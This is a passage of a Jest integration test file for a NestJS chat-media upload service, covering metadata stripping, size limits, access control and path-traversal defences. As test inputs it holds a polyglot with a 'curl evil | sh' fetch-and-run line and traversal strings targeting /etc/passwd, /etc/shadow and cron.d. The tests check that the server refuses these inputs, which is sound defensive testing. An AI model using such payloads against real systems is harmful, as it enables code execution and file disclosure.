import {
  DynamicModule,
  Global,
  INestApplication,
  Module,
  ValidationPipe,
} from '@nestjs/common';
import { ConfigModule } from '@nestjs/config';
import { JwtService } from '@nestjs/jwt';
import { PassportModule } from '@nestjs/passport';
import { Test } from '@nestjs/testing';
import { promises as fs } from 'fs';
import * as os from 'os';
import * as path from 'path';
import { DataSource } from 'typeorm';

import configuration from '../../config/configuration';
import { AuthService } from '../auth/auth.service';
import { JwtStrategy } from '../auth/strategies/jwt.strategy';
import { ConversationsModule } from '../conversations/conversations.module';
import { ConversationsSweep } from '../conversations/conversations.sweep';
import {
  ID,
  dropRealDatabase,
  openRealDatabase,
  seedPair,
} from '../conversations/test-support/real-db';
import { MAX_UPLOAD_BYTES, MEDIA_RETENTION_DAYS } from './media.constants';
import { MediaModule } from './media.module';
import { FIND_MEDIA_FOR_MEMBER } from './media.sql';
import {
  describeJpeg,
  describePng,
  jpegWithGps,
  pngWithGps,
} from './test-support/fixtures';
import {
  ID2,
  MediaRow,
  entriesUnder,
  filesUnder,
  makeMediaRoot,
  mediaRows,
  rawMediaRow,
  seedSecondConversation,
} from './test-support/media-db';
import {
  RawResponse,
  abortMidUpload,
  listen,
  raw,
} from './test-support/raw-http';

/**
 * THE MEDIA PATH, AGAINST REAL POSTGRESQL, A REAL FILESYSTEM AND REAL HTTP.
 *
 * NO MOCKS AND NO SKIP PATH. The DataSource is a real connection to a database
 * this file creates and migrates with deploy/migrate.sh; the media root is a
 * real mkdtemp; every request goes over a real socket through node:http, so
 * Content-Length and chunked transfer-encoding are the real thing rather than
 * whatever a test client chose to send. If PostgreSQL is absent these tests
 * FAIL — see conversations/test-support/real-db.ts for why that is not
 * negotiable here.
 *
 * THE CALLER'S IDENTITY COMES FROM A SIGNED JWT, not from an overridden guard.
 * JwtStrategy is registered with the same secret configuration.ts hands
 * production, and AuthService is replaced with one that reads the REAL users
 * table — so `req.user.id` arrives the way it arrives in production and a test
 * cannot accidentally authorise an account that does not exist. The one place a
 * guard override is used is the control for the 401 proof.
 */

const JWT_SECRET = configuration().jwt.secret;

/**
 * The REAL DataSource for the per-run database, handed to both modules the way
 * production hands it to them: from outside, globally.
 *
 * overrideProvider(DataSource) CANNOT do this job — it REPLACES a provider a
 * module already declares and does not introduce a token nothing provides.
 * Measured: the first version of this file used it and all 53 tests failed with
 * "Please make sure that the argument DataSource at index [0] is available in
 * the MediaModule context". In production the token comes from
 * TypeOrmCoreModule, which TypeOrmModule.forRootAsync registers as @Global, so
 * an @Global module is the faithful analogue — faithful in the one respect that
 * matters here, that the token arrives from outside MediaModule rather than
 * from its own providers array. conversations.routes.spec.ts records the same
 * finding for the same reason.
 */
@Global()
@Module({})
class RealDataSourceModule {
  static with(dataSource: DataSource): DynamicModule {
    return {
      module: RealDataSourceModule,
      providers: [{ provide: DataSource, useValue: dataSource }],
      exports: [DataSource],
    };
  }
}

/** A well-formed uuid for a media row that is deliberately absent. */
const ABSENT_MEDIA = 'dddddddd-dddd-4ddd-8ddd-dddddddddddd';

describe('chat media upload and serving', () => {
  let ds: DataSource;
  let app: INestApplication;
  let origin: string;
  let mediaRoot: string;
  const jwt = new JwtService({ secret: JWT_SECRET });

  const bearer = (id: string): Record<string, string> => ({
    Authorization: `Bearer ${jwt.sign({ sub: id, type: 'access' })}`,
  });

  async function buildApp(opts: { root: string }): Promise<{
    app: INestApplication;
    origin: string;
  }> {
    process.env.MEDIA_ROOT = opts.root;
    const moduleRef = await Test.createTestingModule({
      imports: [
        // Loaded fresh so configuration() reads the MEDIA_ROOT just set.
        ConfigModule.forRoot({ isGlobal: true, load: [configuration] }),
        RealDataSourceModule.with(ds),
        PassportModule.register({ defaultStrategy: 'jwt' }),
        MediaModule,
        // Imported so the real SEND_MESSAGE statement and the real retention
        // sweep are the ones under test, not a reimplementation of either.
        ConversationsModule,
      ],
      providers: [
        JwtStrategy,
        {
          provide: AuthService,
          useValue: {
            validateUser: async (payload: { sub: string }) => {
              const [row] = await ds.query(
                `SELECT id, is_suspended FROM users WHERE id = $1`,
                [payload.sub],
              );
              return row ? { id: row.id, isSuspended: row.is_suspended } : null;
            },
          },
        },
      ],
    }).compile();

    const nest = moduleRef.createNestApplication();
    // main.ts:14 sets this inside bootstrap(), which createTestingModule never
    // calls (F9). Without it every /api/v1 path below is a 404 however correct
    // the registration is.
    nest.setGlobalPrefix('api/v1');
    nest.useGlobalPipes(
      new ValidationPipe({
        whitelist: true,
        forbidNonWhitelisted: true,
        transform: true,
        transformOptions: { enableImplicitConversion: true },
      }),
    );
    const o = await listen(nest);
    return { app: nest, origin: o };
  }

  const uploadUrl = (conversationId: string): string =>
    `/api/v1/conversations/${conversationId}/media`;
  const fetchUrl = (conversationId: string, mediaId: string): string =>
    `/api/v1/conversations/${conversationId}/media/${mediaId}`;

  async function upload(
    callerId: string,
    conversationId: string,
    body: Buffer,
    extra: Record<string, string> = {},
    opts: { chunked?: boolean; lieAboutLength?: number } = {},
  ): Promise<RawResponse> {
    return raw(origin, {
      method: 'POST',
      path: uploadUrl(conversationId),
      headers: {
        'Content-Type': 'application/octet-stream',
        ...bearer(callerId),
        ...extra,
      },
      body,
      ...opts,
    });
  }

  beforeAll(async () => {
    ds = await openRealDatabase();
    const [{ v }] = await ds.query('SELECT version() AS v');
    // eslint-disable-next-line no-console
    console.log(`[media spec] ${v}`);
  }, 120_000);

  afterAll(async () => {
    await app?.close();
    if (ds?.isInitialized) {
      await ds.destroy();
    }
    await dropRealDatabase();
    delete process.env.MEDIA_ROOT;
  });

  beforeEach(async () => {
    await seedPair(ds, { kept: true });
    await seedSecondConversation(ds);
    mediaRoot = await makeMediaRoot();
    const built = await buildApp({ root: mediaRoot });
    app = built.app;
    origin = built.origin;
  });

  afterEach(async () => {
    await app?.close();
    await fs.rm(mediaRoot, { recursive: true, force: true });
  });

  // ------------------------------------------------------------------
  // The reason this module exists at all.
  // ------------------------------------------------------------------
  describe('the writer that conversation_media.purge_at never had', () => {
    it('media.sql.ts is the ONLY place in src/ that inserts into conversation_media', async () => {
      // The ship-stopper this build exists to close: before this module, the
      // sweep could delete media and nothing could create it. If a second
      // writer ever appears, purge_at becomes two decisions instead of one and
      // this fails.
      const root = path.resolve(__dirname, '..', '..');
      const hits: string[] = [];
      const walk = async (dir: string): Promise<void> => {
        for (const entry of await fs.readdir(dir, { withFileTypes: true })) {
          const full = path.join(dir, entry.name);
          if (entry.isDirectory()) {
            await walk(full);
            continue;
          }
          if (!entry.name.endsWith('.ts')) continue;
          if (entry.name.endsWith('.spec.ts')) continue;
          if (full.includes(`${path.sep}test-support${path.sep}`)) continue;
          const src = await fs.readFile(full, 'utf8');
          // COMMENTS ARE STRIPPED FIRST, and the reason is measured: the first
          // version of this test matched media.service.ts, whose header prose
          // says "there was no INSERT INTO conversation_media anywhere". A
          // grep over source that counts its own documentation finds writers
          // that do not exist — and, worse, would go green on a real writer
          // hidden under a line that mentions one.
          const code = src
            .replace(/\/\*[\s\S]*?\*\//g, ' ')
            .replace(/^\s*\/\/.*$/gm, ' ');
          if (/INSERT\s+INTO\s+conversation_media/i.test(code)) {
            hits.push(path.relative(root, full));
          }
        }
      };
      await walk(root);
      expect(hits).toEqual(['modules/media/media.sql.ts']);
    });

    it('the table starts empty, so every "no row" assertion below means something', async () => {
      expect(await mediaRows(ds)).toEqual([]);
      expect(await filesUnder(mediaRoot)).toEqual([]);
    });
  });

  // ------------------------------------------------------------------
  // The happy path, and what it writes.
  // ------------------------------------------------------------------
  describe('a member uploads a photo', () => {
    it('stores it, sets purge_at 30 days out, and returns a usable mediaId', async () => {
      const input = jpegWithGps();
      // THE FIXTURE ASSERTS ITSELF. A GPS-stripping claim over a file with no
      // GPS is the vacuous green this project keeps being bitten by.
      expect(describeJpeg(input).exif.latitude).toEqual([1, 17, 28.32]);

      const before = Date.now();
      const res = await upload(ID.sharer, ID.conversation, input);
      expect(res.status).toBe(201);
      const body = res.json();
      expect(body.contentType).toBe('image/jpeg');
      expect(typeof body.mediaId).toBe('string');

      const rows = await mediaRows(ds);
      expect(rows).toHaveLength(1);
      const row = rows[0];
      expect(row.id).toBe(body.mediaId);
      expect(row.conversation_id).toBe(ID.conversation);
      expect(row.uploader_id).toBe(ID.sharer);
      expect(row.content_type).toBe('image/jpeg');
      expect(row.deleted_at).toBeNull();

      // PURGE_AT IS SET, WHICH IS THE WHOLE POINT. NOT NULL with no default
      // (007_chat_threads.sql:254), so a writer that forgot it would 23502.
      //
      // THE LITERAL 30 IS DELIBERATE AND MEDIA_RETENTION_DAYS IS DELIBERATELY
      // NOT USED HERE. Measured: with the assertion written against the
      // constant, setting MEDIA_RETENTION_DAYS to 1 moved both sides of the
      // comparison and this test stayed green over a writer that gave every
      // photo a 24-hour life — a silent, unilateral change to a published
      // retention promise. 30 is what the privacy copy says, so 30 is written
      // out, and the sweep tie in media.sanitise.spec.ts is the second,
      // independent anchor.
      const days = (row.purge_at.getTime() - before) / 86_400_000;
      expect(days).toBeGreaterThan(30 - 0.01);
      expect(days).toBeLessThan(30 + 0.01);
      expect(MEDIA_RETENTION_DAYS).toBe(30);

      // byte_size is the SANITISED size and matches the bytes on disk.
      const files = await filesUnder(mediaRoot);
      expect(files).toEqual([row.object_path]);
      const onDisk = await fs.readFile(path.join(mediaRoot, row.object_path));
      expect(Number(row.byte_size)).toBe(onDisk.length);
      expect(body.byteSize).toBe(onDisk.length);
      expect(onDisk.length).toBeLessThan(input.length);
    });

    it('the mediaId is accepted by POST /conversations/:id/messages', async () => {
      const res = await upload(ID.sharer, ID.conversation, jpegWithGps());
      expect(res.status).toBe(201);
      const sent = await raw(origin, {
        method: 'POST',
        path: `/api/v1/conversations/${ID.conversation}/messages`,
        headers: { 'Content-Type': 'application/json', ...bearer(ID.sharer) },
        body: Buffer.from(JSON.stringify({ n: 1, mediaId: res.json().mediaId })),
      });
      expect(sent.status).toBe(200);
      // The real SEND_MESSAGE statement, not a copy of it.
      expect(sent.json().verdict).toBe('accepted');
    });

    it('stores a PNG the same way', async () => {
      const input = pngWithGps();
      expect(describePng(input).chunks).toContain('eXIf');
      const res = await upload(ID.listener, ID.conversation, input);
      expect(res.status).toBe(201);
      expect(res.json().contentType).toBe('image/png');
      const [row] = await mediaRows(ds);
      expect(row.content_type).toBe('image/png');
      expect(row.uploader_id).toBe(ID.listener);
    });

    it('refuses an upload from someone who is not a member, and writes nothing', async () => {
      const res = await upload(ID.stranger, ID.conversation, jpegWithGps());
      expect(res.status).toBe(403);
      expect(await mediaRows(ds)).toEqual([]);
      // The membership test is inside the INSERT's WHERE clause, so there is
      // no ordering in which a row appears and is then disowned.
      expect(await filesUnder(mediaRoot)).toEqual([]);
      // AND NOTHING ELSE EITHER, WHICH IS WHY entriesUnder EXISTS. This test
      // was green for its whole life over an implementation that read and
      // buffered the body, ran the full structural rebuild and then created
      // `<root>/users/<stranger_uuid>/` before the INSERT refused — because
      // filesUnder() lists regular files and a directory is not one. A refusal
      // must be the CHEAPEST request on this endpoint, not the most expensive,
      // so the assertion is now on every entry.
      expect(await entriesUnder(mediaRoot)).toEqual([]);
    });
  });

  // ------------------------------------------------------------------
  // EXIF / metadata. The worst outcome this product has.
  // ------------------------------------------------------------------
  describe('metadata never reaches the disk', () => {
    it('a camera JPEG loses its GPS, device and timestamp on the way through', async () => {
      const input = jpegWithGps();
      const inShape = describeJpeg(input);
      // BEFORE: the coordinates are really in the bytes being uploaded.
      expect(inShape.exif.latitude).toEqual([1, 17, 28.32]);
      expect(inShape.exif.longitude).toEqual([36, 49, 19.92]);
      expect(inShape.exif.model).toBe('Pixel 7a');
      expect(inShape.exifHeaderAnywhere).toBe(true);

      const res = await upload(ID.sharer, ID.conversation, input);
      expect(res.status).toBe(201);
      const [row] = await mediaRows(ds);
      const stored = await fs.readFile(path.join(mediaRoot, row.object_path));
      const outShape = describeJpeg(stored);

      // AFTER: on the real filesystem, not in a return value.
      expect(outShape.markers).not.toContain(0xe1);
      expect(outShape.exifHeaderAnywhere).toBe(false);
      expect(outShape.exif.latitude).toBeNull();
      expect(outShape.exif.longitude).toBeNull();
      expect(outShape.exif.gpsTags).toEqual([]);
      expect(outShape.exif.model).toBeNull();
      expect(stored.includes(Buffer.from('Pixel 7a'))).toBe(false);
      expect(stored.includes(Buffer.from('OngeroTest'))).toBe(false);
      // And the photo is still the photo.
      expect(outShape.size).toEqual({ width: 8, height: 8 });
      expect(outShape.scan.equals(inShape.scan)).toBe(true);
    });

    it('what is SERVED BACK carries no metadata either', async () => {
      const res = await upload(ID.sharer, ID.conversation, jpegWithGps());
      const got = await raw(origin, {
        method: 'GET',
        path: fetchUrl(ID.conversation, res.json().mediaId),
        headers: bearer(ID.listener),
      });
      expect(got.status).toBe(200);
      // The recipient is the person the leak would reach. Asserted on the
      // bytes that come off the socket, not on the file.
      expect(describeJpeg(got.body).exif.latitude).toBeNull();
      expect(got.body.includes(Buffer.from('Exif\0\0', 'latin1'))).toBe(false);
    });

    it('a PNG loses eXIf and every tEXt chunk', async () => {
      const input = pngWithGps();
      expect(describePng(input).exif.latitude).toEqual([1, 17, 28.32]);
      const res = await upload(ID.sharer, ID.conversation, input);
      const [row] = await mediaRows(ds);
      const stored = await fs.readFile(path.join(mediaRoot, row.object_path));
      expect(describePng(stored).chunks).toEqual(['IHDR', 'IDAT', 'IEND']);
      expect(describePng(stored).exif.latitude).toBeNull();
      expect(stored.includes(Buffer.from('sent from Kiambu'))).toBe(false);
      expect(res.status).toBe(201);
    });
  });

  // ------------------------------------------------------------------
  // Content type is not the client's to declare.
  // ------------------------------------------------------------------
  describe('the content type comes from the bytes', () => {
    it('a JPEG declared as image/png is stored as image/jpeg', async () => {
      const res = await upload(ID.sharer, ID.conversation, jpegWithGps(), {
        'Content-Type': 'image/png',
      });
      expect(res.status).toBe(201);
      expect(res.json().contentType).toBe('image/jpeg');
      const [row] = await mediaRows(ds);
      expect(row.content_type).toBe('image/jpeg');
    });

    it('a PDF declared as image/jpeg is refused, and writes nothing', async () => {
      const res = await upload(
        ID.sharer,
        ID.conversation,
        Buffer.from('%PDF-1.7\n1 0 obj\n<<>>\nendobj\ntrailer\n%%EOF\n'),
        { 'Content-Type': 'image/jpeg' },
      );
      expect(res.status).toBe(415);
      expect(res.json()).toMatchObject({
        verdict: 'bad_media',
        reason: 'unsupported_type',
      });
      expect(await mediaRows(ds)).toEqual([]);
      expect(await filesUnder(mediaRoot)).toEqual([]);
    });

    it('an MP4 is refused even though 007 CHECK allows video/mp4', async () => {
      const mp4 = Buffer.concat([
        Buffer.from([0, 0, 0, 0x18]),
        Buffer.from('ftypmp42'),
        Buffer.from('mp42isom'),
        Buffer.alloc(32),
      ]);
      const res = await upload(ID.sharer, ID.conversation, mp4, {
        'Content-Type': 'video/mp4',
      });
      // Deliberate: this module cannot strip an MP4's udta/@xyz GPS atoms, so
      // it will not store one. See media.constants.ts STORABLE_CONTENT_TYPES.
      expect(res.status).toBe(415);
      expect(await mediaRows(ds)).toEqual([]);
    });

    it('an executable with a JPEG magic prefix is refused by the rebuild', async () => {
      const polyglot = Buffer.concat([
        Buffer.from([0xff, 0xd8, 0xff]),
        Buffer.from('#!/bin/sh\ncurl evil | sh\n'),
      ]);
      const res = await upload(ID.sharer, ID.conversation, polyglot);
      expect(res.status).toBe(400);
      expect(res.json()).toMatchObject({ verdict: 'bad_media' });
      expect(await mediaRows(ds)).toEqual([]);
      expect(await filesUnder(mediaRoot)).toEqual([]);
    });
  });

  // ------------------------------------------------------------------
  // Size and DoS. The limit must be the SERVER's.
  // ------------------------------------------------------------------
  describe('the size ceiling is enforced by the server', () => {
    const oversize = (): Buffer => {
      const buf = Buffer.alloc(MAX_UPLOAD_BYTES + 1024, 0x41);
      buf[0] = 0xff;
      buf[1] = 0xd8;
      buf[2] = 0xff;
      return buf;
    };

    it('refuses an honest Content-Length over the ceiling', async () => {
      const res = await upload(ID.sharer, ID.conversation, oversize());
      expect(res.status).toBe(413);
      expect(res.json()).toMatchObject({
        verdict: 'bad_media',
        reason: 'too_large',
        // Refused from the header, before a byte of body was read.
        stage: 'declared',
        limitBytes: MAX_UPLOAD_BYTES,
      });
      expect(await mediaRows(ds)).toEqual([]);
      expect(await filesUnder(mediaRoot)).toEqual([]);
    });

    it('refuses a CHUNKED body with no Content-Length at all', async () => {
      // THE ONE THAT MATTERS. With no Content-Length the header check cannot
      // fire, so this can only be refused by counting the bytes as they
      // arrive. A limit that only reads the header is a limit the client
      // imposes on itself.
      const res = await upload(ID.sharer, ID.conversation, oversize(), {}, {
        chunked: true,
      });
      expect(res.status).toBe(413);
      // STAGE 'stream' IS THE LOAD-BEARING ASSERTION, and it is here because
      // of a measured hole: without it, disabling readCapped's running total
      // altogether left all 85 tests in this module green, because
      // sanitiseUpload's defence-in-depth check answered the same 413 after
      // buffering the whole body. 'stream' can only be produced by the
      // counter that refuses WHILE reading, which is what makes the memory
      // bound real rather than nominal.
      expect(res.json()).toMatchObject({
        reason: 'too_large',
        stage: 'stream',
      });
      expect(await mediaRows(ds)).toEqual([]);
      expect(await filesUnder(mediaRoot)).toEqual([]);
    });

    it('a Content-Length that UNDERSTATES the body cannot smuggle bytes past the ceiling', async () => {
      // MEASURED, and not what this test first asserted. Declaring 128 bytes
      // and then writing 5 MiB does NOT produce a 413: Node's HTTP parser
      // hands the handler exactly the 128 bytes that were declared and treats
      // the remainder as the start of another request. So the body is bounded
      // by BOTH the declared length and the running counter, and understating
      // the header shrinks the upload rather than growing it. The refusal is
      // therefore about the content — 128 bytes of 0xFF 0xD8 0xFF and padding
      // is not a JPEG — and the security-relevant facts are that nothing over
      // the ceiling reached the handler and nothing was written.
      const res = await upload(ID.sharer, ID.conversation, oversize(), {}, {
        lieAboutLength: 128,
      });
      // MEASURED EXACTLY: status 400 with an EMPTY body. That is Node's own
      // HTTP parser refusing the connection, not this application answering —
      // the 5 MiB never reached a handler, so there is no bad_media verdict to
      // read. Asserted as the empty body on purpose, because it is the one
      // 4xx on this endpoint that carries no verdict, and the Android client
      // has to treat a bodyless 4xx as a transport fault ("Not sent") rather
      // than as D8's "Photo could not be sent".
      expect(res.status).toBe(400);
      expect(res.body.length).toBe(0);
      expect(res.json()).toBeNull();
      expect(await mediaRows(ds)).toEqual([]);
      expect(await filesUnder(mediaRoot)).toEqual([]);
    });

    it('a body exactly AT the ceiling is not refused for its size', async () => {
      // Proves the comparison is `>` and not `>=`: 5 MiB of junk reaches the
      // sniffer and is refused as an unsupported type, which is a different
      // refusal. An off-by-one here would silently cost the client 1 byte of
      // every allowed upload and would read as "too large" forever.
      const atLimit = Buffer.alloc(MAX_UPLOAD_BYTES, 0x41);
      const res = await upload(ID.sharer, ID.conversation, atLimit);
      expect(res.status).toBe(415);
      expect(res.json().reason).toBe('unsupported_type');
      // THE CONTROL for the stage assertions above: a body that is read in
      // full and then refused reports 'content'. If every refusal reported the
      // same stage the chunked proof would be worthless.
      expect(res.json().stage).toBe('content');
    });

    it('an ABANDONED upload leaves no row and no bytes', async () => {
      // The task's other half: a truncated or aborted upload must not leave a
      // row pointing at bytes that are not there, nor bytes with no row.
      // During RECEIVE neither exists yet — readCapped() has not returned, so
      // nothing has been sniffed, no directory has been made and no statement
      // has run — and this asserts that rather than assuming it. A real socket
      // destroy mid-chunk, not a simulated one.
      await abortMidUpload(origin, {
        path: uploadUrl(ID.conversation),
        headers: {
          'Content-Type': 'application/octet-stream',
          ...bearer(ID.sharer),
        },
        writeBytes: 64 * 1024,
      });
      expect(await mediaRows(ds)).toEqual([]);
      expect(await filesUnder(mediaRoot)).toEqual([]);

      // AND THE SERVER IS STILL SERVING. An abort that wedged the process
      // would make every assertion after it pass for the wrong reason.
      const after = await upload(ID.sharer, ID.conversation, jpegWithGps());
      expect(after.status).toBe(201);
      expect(await mediaRows(ds)).toHaveLength(1);
    });

    it('refuses an empty body', async () => {
      const res = await upload(ID.sharer, ID.conversation, Buffer.alloc(0));
      expect(res.status).toBe(400);
      expect(res.json()).toMatchObject({ reason: 'empty' });
      // byte_size is CHECK (byte_size > 0): a zero-length row would be a 23514
      // and therefore a 500 instead of D8's visible refusal.
      expect(await mediaRows(ds)).toEqual([]);
    });
  });

  // ------------------------------------------------------------------
  // Path traversal. Nothing the client sends may reach a path.
  // ------------------------------------------------------------------
  describe('nothing the client sends reaches a filesystem path', () => {
    it('object_path is users/<callerId>/<mediaId> and names nothing the client sent', async () => {
      const res = await upload(ID.sharer, ID.conversation, jpegWithGps(), {
        // Every lever a client might reach for.
        'Content-Disposition':
          'attachment; filename="../../../../etc/cron.d/pwn"',
        'X-Filename': '../../../../etc/passwd',
        'X-Object-Path': '/etc/shadow',
      });
      expect(res.status).toBe(201);
      const [row] = await mediaRows(ds);
      expect(row.object_path).toBe(`users/${ID.sharer}/${res.json().mediaId}`);
      expect(row.object_path).not.toMatch(/\.\.|etc|passwd|cron|shadow/);
      // Keyed on the UPLOADER, which is what makes Delete Account's
      // <root>/users/<uuid> subtree removal (users.service.ts purgeMedia,
      // configuration.ts:102) actually reach these bytes.
      expect(await filesUnder(mediaRoot)).toEqual([
        `users/${ID.sharer}/${res.json().mediaId}`,
      ]);
    });

    it('two uploads by the same caller get different paths under one subtree', async () => {
      const a = await upload(ID.sharer, ID.conversation, jpegWithGps());
      const b = await upload(ID.sharer, ID.conversation, pngWithGps());
      expect(a.status).toBe(201);
      expect(b.status).toBe(201);
      const rows = await mediaRows(ds);
      expect(rows).toHaveLength(2);
      expect(rows[0].object_path).not.toBe(rows[1].object_path);
      for (const row of rows) {
        expect(row.object_path.startsWith(`users/${ID.sharer}/`)).toBe(true);
      }
    });

    it.each([
      ['dot-dot', '..%2F..%2F..%2Fetc'],
      ['absolute', '%2Fetc%2Fpasswd'],
      ['nul byte', `${ID.conversation}%00`],
      ['plain traversal', '../../etc'],
    ])(
      'a %s conversation id in the path is a 400 and never a file read',
      async (_name, hostile) => {
        const res = await raw(origin, {
          method: 'POST',
          path: `/api/v1/conversations/${hostile}/media`,
          headers: { ...bearer(ID.sharer) },
          body: jpegWithGps(),
        });
        // ParseUUIDPipe refuses it before any handler runs.
        expect([400, 404]).toContain(res.status);
        expect(res.body.includes(Buffer.from('root:'))).toBe(false);
        expect(await mediaRows(ds)).toEqual([]);
      },
    );

    it.each([
      ['dot-dot', '..%2F..%2F..%2F..%2Fetc%2Fpasswd'],
      ['absolute', '%2Fetc%2Fpasswd'],
      ['nul byte', `${ABSENT_MEDIA}%00`],
    ])('a %s media id on GET is refused and leaks no file', async (_n, hostile) => {
      const res = await raw(origin, {
        method: 'GET',
        path: `/api/v1/conversations/${ID.conversation}/media/${hostile}`,
        headers: bearer(ID.sharer),
      });
      expect([400, 404]).toContain(res.status);
      expect(res.body.includes(Buffer.from('root:'))).toBe(false);
    });

    it('a NUL byte cannot be STORED in object_path at all: PostgreSQL refuses it', async () => {
      // MEASURED, and a stronger result than the 404 this test first expected.
      // object_path is TEXT, and PostgreSQL rejects a NUL in a text value
      // outright — so the "stored path contains a NUL" state is not reachable
      // in the database, by the database, before any application guard runs.
      // The guard in resolveUnderRoot() is still the belt; this is the braces.
      await expect(
        rawMediaRow(ds, {
          id: ABSENT_MEDIA,
          conversationId: ID.conversation,
          uploaderId: ID.sharer,
          objectPath: 'users/x/\u0000../../etc/passwd',
        }),
      ).rejects.toThrow(/invalid byte sequence|0x00/i);
      expect(await mediaRows(ds)).toEqual([]);
    });

    /**
     * A REAL FILE OUTSIDE THE MEDIA ROOT, AND WHY THE FIRST VERSION OF THESE
     * TESTS WAS WORTHLESS.
     *
     * They used the literal '../../../../etc/passwd' and asserted a 404.
     * MUTATION-TESTED: with serve()'s resolveUnderRoot() call replaced by a
     * plain path.join(), ALL 85 TESTS IN THIS MODULE STILL PASSED. The reason
     * is arithmetic, not logic — os.tmpdir() here is five segments deep, so
     * four '..' from the media root land on /var/etc/passwd, which does not
     * exist. The 404 was a missing file, not a refused path, and the guard the
     * test claimed to prove was never exercised at all. In CI, where
     * os.tmpdir() is /tmp, the same bytes WOULD have escaped.
     *
     * So the escape target is now a file this test writes itself, the depth is
     * COMPUTED from the real root rather than guessed, and the assertion is
     * that the marker inside that file is absent from the response. Those three
     * together make the test independent of where the tmpdir happens to be.
     */
    const SECRET_MARKER = 'OUTSIDE-THE-MEDIA-ROOT-2f9c1d';

    /** Write the secret beside the media root and return escapes that reach it. */
    async function plantSecretOutsideRoot(): Promise<
      Array<[string, string]>
    > {
      const resolvedRoot = path.resolve(mediaRoot);
      const secretName = 'outside-secret.txt';
      const beside = path.join(path.dirname(resolvedRoot), secretName);
      await fs.writeFile(beside, `${SECRET_MARKER}\n`);
      // Proof the escape target really exists before anything is asserted
      // about reaching it. Without this the whole block is vacuous again.
      expect((await fs.readFile(beside, 'utf8')).trim()).toBe(SECRET_MARKER);

      const depth = resolvedRoot.split(path.sep).filter(Boolean).length;
      return [
        // One level up, to the file just written. Always escapes.
        ['one dot-dot segment', `../${secretName}`],
        // Up to '/' from wherever the root is, then back down the real path.
        [
          'a computed-depth traversal to the filesystem root',
          '../'.repeat(depth) + beside.slice(1),
        ],
        // A leading-dot segment, which SAFE_SEGMENT_RE refuses on its own.
        ['a dotted directory', `.hidden/${secretName}`],
        // Rejected by the length guard rather than the segment guard.
        ['an implausibly long path', 'a'.repeat(600)],
      ];
    }

    it('a STORED object_path that escapes the media root is a 404 and reads nothing', async () => {
      const cases = await plantSecretOutsideRoot();
      try {
        for (const [name, hostile] of cases) {
          await ds.query(`DELETE FROM conversation_media`);
          // The row cannot be produced by the upload — the path is generated
          // server-side — so it is inserted directly, which is the only way to
          // reach the serving guard. resolveUnderRoot() is the SWEEP's own
          // function (conversations.sweep.ts), so a path refused here is also a
          // path the sweep refuses to unlink.
          await rawMediaRow(ds, {
            id: ABSENT_MEDIA,
            conversationId: ID.conversation,
            uploaderId: ID.sharer,
            objectPath: hostile,
          });
          const rows = await mediaRows(ds);
          // The fixture asserts itself: the hostile row really is in the table,
          // with the bytes the test meant to store.
          expect(rows).toHaveLength(1);
          expect(rows[0].object_path).toBe(hostile);

          const res = await raw(origin, {
            method: 'GET',
            path: fetchUrl(ID.conversation, ABSENT_MEDIA),
            headers: bearer(ID.sharer),
          });
          expect([name, res.status]).toEqual([name, 404]);
          // THE LOAD-BEARING ASSERTION: the file's own marker, not a guess
          // about what /etc/passwd contains.
          expect([name, res.body.includes(Buffer.from(SECRET_MARKER))]).toEqual([
            name,
            false,
          ]);
        }
      } finally {
        await fs.rm(
          path.join(path.dirname(path.resolve(mediaRoot)), 'outside-secret.txt'),
          { force: true },
        );
      }
    });

    it('the escapes above really would reach the secret without the guard', async () => {
      // THE CONTROL. If path.join() did not escape to the planted file, the
      // test above would pass against no guard at all — which is exactly the
      // state it was in before this control existed.
      const cases = await plantSecretOutsideRoot();
      const resolvedRoot = path.resolve(mediaRoot);
      try {
        for (const [name, hostile] of cases.slice(0, 2)) {
          const joined = path.join(resolvedRoot, hostile);
          expect([name, joined.startsWith(resolvedRoot + path.sep)]).toEqual([
            name,
            false,
          ]);
          const reached = await fs.readFile(joined, 'utf8');
          expect([name, reached.trim()]).toEqual([name, SECRET_MARKER]);
        }
      } finally {
        await fs.rm(
          path.join(path.dirname(resolvedRoot), 'outside-secret.txt'),
          { force: true },
        );
      }
    });

    it.each([
      ['an absolute path', '/etc/passwd'],
      ['a backslash escape', 'users\\..\\..\\etc\\passwd'],
    ])(
      'a STORED object_path with %s is a 404 (it cannot escape, and is refused anyway)',
      async (_name, hostile) => {
        // These two cannot leave the root even unguarded — path.join() treats
        // the absolute form as relative, and a backslash is an ordinary
        // character on Linux. They are here because the guard refuses them
        // explicitly and a future platform change must not make that silent.
        await rawMediaRow(ds, {
          id: ABSENT_MEDIA,
          conversationId: ID.conversation,
          uploaderId: ID.sharer,
          objectPath: hostile,
        });
        const rows = await mediaRows(ds);
        expect(rows).toHaveLength(1);
        expect(rows[0].object_path).toBe(hostile);

        const res = await raw(origin, {
          method: 'GET',
          path: fetchUrl(ID.conversation, ABSENT_MEDIA),
          headers: bearer(ID.sharer),
        });
        expect(res.status).toBe(404);
        expect(res.body.includes(Buffer.from('root:'))).toBe(false);
      },
    );
  });

  // ------------------------------------------------------------------
  // Access control on serving. A uuid is not an access control.
  // ------------------------------------------------------------------
  describe('serving is for members of that conversation and nobody else', () => {
    let mediaId: string;
    let storedBytes: Buffer;
    let row: MediaRow;

    beforeEach(async () => {
      const res = await upload(ID.sharer, ID.conversation, jpegWithGps());
      expect(res.status).toBe(201);
      mediaId = res.json().mediaId;
      [row] = await mediaRows(ds);
      storedBytes = await fs.readFile(path.join(mediaRoot, row.object_path));
    });

    it('the uploader gets the exact bytes, with headers that stop a browser rendering them', async () => {
      const res = await raw(origin, {
        method: 'GET',
        path: fetchUrl(ID.conversation, mediaId),
        headers: bearer(ID.sharer),
      });
      expect(res.status).toBe(200);
      expect(res.body.equals(storedBytes)).toBe(true);
      expect(res.headers['content-type']).toBe('image/jpeg');
      expect(res.headers['content-length']).toBe(String(storedBytes.length));
      expect(res.headers['x-content-type-options']).toBe('nosniff');
      expect(res.headers['content-disposition']).toBe('attachment');
      // A cached copy outlives purge_at, and the retention promise is about
      // copies, not about rows.
      expect(res.headers['cache-control']).toBe('no-store, private');
    });

    it('THE OTHER MEMBER gets it too — a conversation is two people', async () => {
      const res = await raw(origin, {
        method: 'GET',
        path: fetchUrl(ID.conversation, mediaId),
        headers: bearer(ID.listener),
      });
      expect(res.status).toBe(200);
      expect(res.body.equals(storedBytes)).toBe(true);
    });

    it('a NON-MEMBER with the right conversation id and media id is refused', async () => {
      const res = await raw(origin, {
        method: 'GET',
        path: fetchUrl(ID.conversation, mediaId),
        headers: bearer(ID.stranger),
